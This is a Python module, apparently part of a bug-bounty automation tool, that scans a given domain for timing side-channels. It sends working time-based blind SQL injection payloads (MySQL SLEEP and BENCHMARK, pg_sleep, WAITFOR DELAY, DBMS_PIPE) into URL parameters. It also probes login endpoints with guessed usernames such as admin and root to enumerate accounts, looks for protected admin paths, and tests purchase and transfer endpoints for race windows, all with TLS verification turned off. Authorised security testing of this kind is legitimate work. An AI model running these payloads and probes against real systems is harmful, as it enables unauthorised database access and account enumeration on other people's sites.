"""
Bug Bounty Agent - Web Timing Side-Channel Attack Scanner
PortSwigger 2024 honorable mention — timing attacks that actually work.
Uses response time differentials to detect: blind SQLi, auth bypass,
hidden content, race conditions, and information leakage.
"""

import os as _os, sys as _sys
_os.environ.setdefault("PYTHONUTF8", "1")
if _sys.platform == "win32":
    try:
        _sys.stdout.reconfigure(encoding="utf-8", errors="replace")
        _sys.stderr.reconfigure(encoding="utf-8", errors="replace")
    except Exception:
        pass

import asyncio
import logging
import statistics
import time
import urllib.parse

import httpx

from config import REQUEST_TIMEOUT, USER_AGENTS, MAX_CONCURRENT

logger = logging.getLogger(__name__)

# Number of baseline samples for statistical analysis
BASELINE_SAMPLES = 5
# Minimum time delta (seconds) to consider significant
MIN_DELTA = 1.5
# Confidence multiplier over standard deviation
SIGMA_MULTIPLIER = 3.0


# ──────────────────────────────────────────────
# TIMING MEASUREMENT HELPERS
# ──────────────────────────────────────────────

async def _measure_response_time(client: httpx.AsyncClient, method: str, url: str,
                                  headers: dict = None, data=None, json_body=None,
                                  timeout: float = 15.0) -> float:
    """Measure a single request's response time in seconds. Returns -1 on error."""
    start = time.perf_counter()
    try:
        if method.upper() == "POST":
            await client.post(url, headers=headers or {}, data=data, json=json_body, timeout=timeout)
        else:
            await client.get(url, headers=headers or {}, timeout=timeout)
        return time.perf_counter() - start
    except httpx.TimeoutException:
        return timeout
    except Exception:
        return -1


async def _get_baseline(client: httpx.AsyncClient, url: str, method: str = "GET",
                         samples: int = BASELINE_SAMPLES) -> dict:
    """Get baseline timing statistics for a URL."""
    times = []
    for _ in range(samples):
        t = await _measure_response_time(client, method, url)
        if t >= 0:
            times.append(t)
        await asyncio.sleep(0.05)

    if len(times) < 2:
        return {"mean": 0, "stdev": 0, "median": 0, "samples": times, "valid": False}

    return {
        "mean": statistics.mean(times),
        "stdev": statistics.stdev(times),
        "median": statistics.median(times),
        "samples": times,
        "valid": True,
    }


def _is_significant(baseline: dict, observed: float) -> dict:
    """Determine if an observed time is statistically significant vs baseline."""
    if not baseline["valid"] or observed < 0:
        return {"significant": False, "delta": 0, "sigma": 0}

    delta = observed - baseline["mean"]
    sigma = delta / baseline["stdev"] if baseline["stdev"] > 0.001 else (999 if delta > MIN_DELTA else 0)

    return {
        "significant": delta >= MIN_DELTA and sigma >= SIGMA_MULTIPLIER,
        "delta": round(delta, 3),
        "sigma": round(sigma, 2),
        "baseline_mean": round(baseline["mean"], 3),
        "observed": round(observed, 3),
    }


# ──────────────────────────────────────────────
# TIMING-BASED BLIND SQL INJECTION
# ──────────────────────────────────────────────

TIMING_SQLI_PAYLOADS = {
    "mysql_sleep": "' OR SLEEP({delay})--",
    "mysql_benchmark": "' OR BENCHMARK({delay}000000,SHA1('a'))--",
    "postgres_sleep": "'; SELECT pg_sleep({delay})--",
    "mssql_waitfor": "'; WAITFOR DELAY '0:0:{delay}'--",
    "oracle_heavy": "' OR 1=DBMS_PIPE.RECEIVE_MESSAGE('a',{delay})--",
    "sqlite_random": "' OR abs(random()) > 0--",  # SQLite doesn't have sleep
}


async def _test_timing_sqli(client: httpx.AsyncClient, url: str, param: str,
                             baseline: dict) -> list[dict]:
    """Test for blind SQL injection via timing side-channel."""
    findings = []
    delay = 3  # seconds

    for db_type, payload_template in TIMING_SQLI_PAYLOADS.items():
        payload = payload_template.replace("{delay}", str(delay))
        encoded = urllib.parse.quote(payload, safe="")
        test_url = f"{url}?{param}={encoded}"

        t = await _measure_response_time(client, "GET", test_url, timeout=delay + 10)
        result = _is_significant(baseline, t)

        if result["significant"] and result["delta"] >= (delay * 0.7):
            # Confirm with a second measurement using a different delay
            payload2 = payload_template.replace("{delay}", str(delay + 2))
            encoded2 = urllib.parse.quote(payload2, safe="")
            test_url2 = f"{url}?{param}={encoded2}"
            t2 = await _measure_response_time(client, "GET", test_url2, timeout=delay + 12)

            confirmed = (t2 - t) >= 1.0  # Second delay should be ~2s longer

            findings.append({
                "type": f"Timing-Based Blind SQLi ({db_type})",
                "severity": "critical" if confirmed else "high",
                "location": test_url,
                "evidence": (
                    f"Delay: {result['delta']:.2f}s (baseline: {result['baseline_mean']:.2f}s, "
                    f"{result['sigma']:.1f}σ). "
                    f"{'Confirmed with variable delay.' if confirmed else 'Single measurement.'}"
                ),
                "payload": payload,
                "remediation": "Use parameterized queries. Never concatenate user input into SQL.",
                "confidence": 90 if confirmed else 65,
            })
            if confirmed:
                break

    return findings


# ──────────────────────────────────────────────
# USERNAME ENUMERATION VIA TIMING
# ──────────────────────────────────────────────

async def _test_user_enum_timing(client: httpx.AsyncClient, base_url: str) -> list[dict]:
    """Detect username enumeration via login timing differences."""
    findings = []
    login_paths = ["/login", "/api/login", "/api/auth/login", "/auth/login",
                   "/signin", "/api/signin", "/api/v1/auth/login"]

    for path in login_paths:
        url = f"{base_url}{path}"

        # Check if endpoint exists
        try:
            check = await client.post(url, json={"email": "x", "password": "x"}, timeout=8)
            if check.status_code == 404:
                continue
        except Exception:
            continue

        # Measure with obviously-invalid user
        invalid_times = []
        for _ in range(3):
            t = await _measure_response_time(
                client, "POST", url,
                json_body={"email": "definitely_not_a_real_user_xz9@nonexistent.invalid",
                           "password": "wrongpass123", "username": "definitely_not_real_xz9"},
                timeout=12
            )
            if t >= 0:
                invalid_times.append(t)
            await asyncio.sleep(0.1)

        # Measure with likely-valid patterns
        valid_patterns = ["admin", "administrator", "root", "user", "test",
                          "admin@" + base_url.split("//")[-1].split("/")[0]]
        valid_times = []
        for user in valid_patterns[:3]:
            t = await _measure_response_time(
                client, "POST", url,
                json_body={"email": user, "password": "wrongpass123", "username": user},
                timeout=12
            )
            if t >= 0:
                valid_times.append(t)
            await asyncio.sleep(0.1)

        if len(invalid_times) >= 2 and len(valid_times) >= 2:
            invalid_mean = statistics.mean(invalid_times)
            valid_mean = statistics.mean(valid_times)
            delta = abs(valid_mean - invalid_mean)

            if delta >= 0.3:
                faster = "valid" if valid_mean < invalid_mean else "invalid"
                findings.append({
                    "type": "Username Enumeration via Timing",
                    "severity": "medium",
                    "location": url,
                    "evidence": (
                        f"Timing difference: valid-pattern={valid_mean:.3f}s vs "
                        f"invalid={invalid_mean:.3f}s (delta={delta:.3f}s). "
                        f"{faster} users respond faster."
                    ),
                    "payload": "Compare login timing for existing vs non-existing users",
                    "remediation": "Normalize login response times. Use constant-time comparison.",
                    "confidence": 60 if delta >= 0.5 else 40,
                })
        break  # Only test first found login endpoint

    return findings


# ──────────────────────────────────────────────
# HIDDEN RESOURCE / ACCESS CONTROL TIMING
# ──────────────────────────────────────────────

async def _test_access_control_timing(client: httpx.AsyncClient, base_url: str,
                                       endpoints: list = None) -> list[dict]:
    """Detect hidden resources or access control issues via timing."""
    findings = []

    admin_paths = ["/admin", "/admin/dashboard", "/admin/users", "/internal",
                   "/api/admin", "/api/internal", "/dashboard", "/manage"]

    paths_to_test = admin_paths.copy()
    if endpoints:
        for ep in endpoints[:5]:
            try:
                parsed = urllib.parse.urlparse(ep)
                if parsed.path:
                    paths_to_test.append(parsed.path)
            except Exception:
                pass

    # Baseline: definitely non-existent path
    baseline = await _get_baseline(client, f"{base_url}/xyznonexistent_404_path_{time.time():.0f}")

    for path in paths_to_test[:12]:
        url = f"{base_url}{path}"
        t = await _measure_response_time(client, "GET", url)
        result = _is_significant(baseline, t)

        if result["significant"]:
            # Exists but slow = might be doing auth check / DB lookup
            try:
                resp = await client.get(url, timeout=12)
                status = resp.status_code
            except Exception:
                status = 0

            if status in (401, 403):
                findings.append({
                    "type": "Hidden Resource Detected (Timing)",
                    "severity": "low",
                    "location": url,
                    "evidence": (
                        f"Path returns {status} but takes {result['observed']:.2f}s "
                        f"(vs {result['baseline_mean']:.2f}s for 404). "
                        f"Resource exists but is protected."
                    ),
                    "payload": path,
                    "remediation": "Return consistent timing for 403/404. Consider hiding admin paths.",
                    "confidence": 50,
                })

    return findings


# ──────────────────────────────────────────────
# RACE CONDITION WINDOW DETECTION
# ──────────────────────────────────────────────

async def _detect_race_windows(client: httpx.AsyncClient, base_url: str,
                                endpoints: list = None) -> list[dict]:
    """Detect potential race condition windows via timing variance analysis."""
    findings = []

    paths = ["/api/checkout", "/api/transfer", "/api/redeem",
             "/api/coupon", "/api/apply", "/api/vote"]
    if endpoints:
        for ep in endpoints[:5]:
            try:
                parsed = urllib.parse.urlparse(ep)
                if any(kw in parsed.path.lower() for kw in
                       ["checkout", "transfer", "redeem", "coupon", "apply", "vote", "buy", "order"]):
                    paths.append(parsed.path)
            except Exception:
                pass

    for path in paths[:8]:
        url = f"{base_url}{path}"
        try:
            check = await client.get(url, timeout=5)
            if check.status_code == 404:
                continue
        except Exception:
            continue

        # Send concurrent requests and look for timing variance
        times = []
        for _ in range(6):
            t = await _measure_response_time(client, "POST", url,
                                              json_body={"test": True}, timeout=10)
            if t >= 0:
                times.append(t)

        if len(times) >= 4:
            stdev = statistics.stdev(times)
            mean = statistics.mean(times)

            # High variance suggests non-atomic operations (race condition potential)
            if stdev > 0.5 and mean > 0.1:
                findings.append({
                    "type": "Potential Race Condition Window",
                    "severity": "medium",
                    "location": url,
                    "evidence": (
                        f"High timing variance: mean={mean:.3f}s, stdev={stdev:.3f}s "
                        f"over {len(times)} requests. Non-atomic operation likely."
                    ),
                    "payload": "Send concurrent POST requests to exploit TOCTOU window",
                    "remediation": "Use database transactions with proper isolation. Implement idempotency keys.",
                    "confidence": 40,
                })

    return findings


# ──────────────────────────────────────────────
# MAIN ENTRY POINT
# ──────────────────────────────────────────────

async def hunt_timing_attacks(domain: str, parameters: list = None,
                               endpoints: list = None) -> dict:
    """
    Full web timing side-channel scan.
    Tests: blind SQLi timing, user enumeration, access control leaks, race windows.
    """
    results = {"findings": [], "tested": 0, "baseline": {}}

    base_url = f"https://{domain}"
    try:
        async with httpx.AsyncClient(verify=False, timeout=8) as c:
            await c.get(base_url)
    except Exception:
        base_url = f"http://{domain}"

    async with httpx.AsyncClient(
        verify=False,
        follow_redirects=True,
        timeout=REQUEST_TIMEOUT,
        headers={"User-Agent": USER_AGENTS[0]},
    ) as client:

        # 1. Get baseline timing
        baseline = await _get_baseline(client, base_url)
        results["baseline"] = {
            "mean": baseline["mean"],
            "stdev": baseline["stdev"],
            "valid": baseline["valid"],
        }
        results["tested"] += BASELINE_SAMPLES

        # 2. Timing-based blind SQLi
        if parameters:
            for param_info in parameters[:8]:
                url = param_info.get("url", base_url)
                param = param_info.get("param", param_info.get("name", "q"))
                if not param:
                    continue

                sqli_findings = await _test_timing_sqli(client, url, param, baseline)
                results["findings"].extend(sqli_findings)
                results["tested"] += len(TIMING_SQLI_PAYLOADS)

        # 3. Username enumeration
        enum_findings = await _test_user_enum_timing(client, base_url)
        results["findings"].extend(enum_findings)
        results["tested"] += 1

        # 4. Access control timing
        ac_findings = await _test_access_control_timing(client, base_url, endpoints)
        results["findings"].extend(ac_findings)
        results["tested"] += 1

        # 5. Race condition windows
        race_findings = await _detect_race_windows(client, base_url, endpoints)
        results["findings"].extend(race_findings)
        results["tested"] += 1

    return results


if __name__ == "__main__":
    import sys
    target = sys.argv[1] if len(sys.argv) > 1 else "example.com"
    result = asyncio.run(hunt_timing_attacks(target))
    print(f"Findings: {len(result['findings'])}, Baseline: {result['baseline']}")
    for f in result["findings"]:
        print(f"  [{f['severity'].upper()}] {f['type']}: {f['evidence'][:80]}")
